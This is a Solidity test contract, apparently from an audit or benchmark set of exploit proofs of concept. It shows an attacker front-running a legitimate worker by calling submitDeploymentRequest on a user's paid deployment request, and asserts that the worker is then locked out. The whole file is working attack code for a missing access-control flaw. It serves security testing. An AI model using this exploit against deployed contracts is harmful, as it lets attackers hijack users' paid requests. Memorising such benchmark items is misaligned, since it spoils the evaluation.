// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_213_L02_r1 is ExhibitHarness {
    address constant USER = address(0xB0B);
    address constant ATTACKER = address(0xBAD);
    address constant LEGIT_WORKER = address(0xC0FFEE);

    bytes4 constant SUBMIT_SELECTOR = bytes4(keccak256("submitDeploymentRequest(bytes32,bytes32)"));

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);

        _victim(USER);
        _attacker(ATTACKER);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));

        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);

        mockToken.mint(USER, 1000e18);
        vm.prank(USER);
        mockToken.approve(address(blueprint), type(uint256).max);

        bytes32 projectA = keccak256("projectA");
        bytes32 projectB = keccak256("projectB");
        bytes32 reqA = _createPaidRequest(USER, projectA);
        bytes32 reqB = _createPaidRequest(USER, projectB);

        vm.prank(LEGIT_WORKER);
        bool okBefore = _probe(
            "submitDeploymentRequest",
            address(blueprint),
            abi.encodeWithSelector(SUBMIT_SELECTOR, projectA, reqA)
        );
        assertTrue(okBefore, "legit pickup before attack failed");

        vm.prank(ATTACKER);
        (bool attackOk,) = address(blueprint).call(
            abi.encodeWithSelector(SUBMIT_SELECTOR, projectB, reqB)
        );
        assertTrue(attackOk, "attacker could not claim request");

        vm.prank(LEGIT_WORKER);
        bool okAfter = _probe(
            "submitDeploymentRequest",
            address(blueprint),
            abi.encodeWithSelector(SUBMIT_SELECTOR, projectB, reqB)
        );
        assertFalse(okAfter, "legit pickup after attack should revert");
    }

    function _createPaidRequest(address user, bytes32 projectId) private returns (bytes32) {
        vm.prank(user);
        return blueprint.createAgentWithToken(
            projectId,
            "base64Proposal",
            address(0),
            "https://server",
            address(mockToken)
        );
    }
}
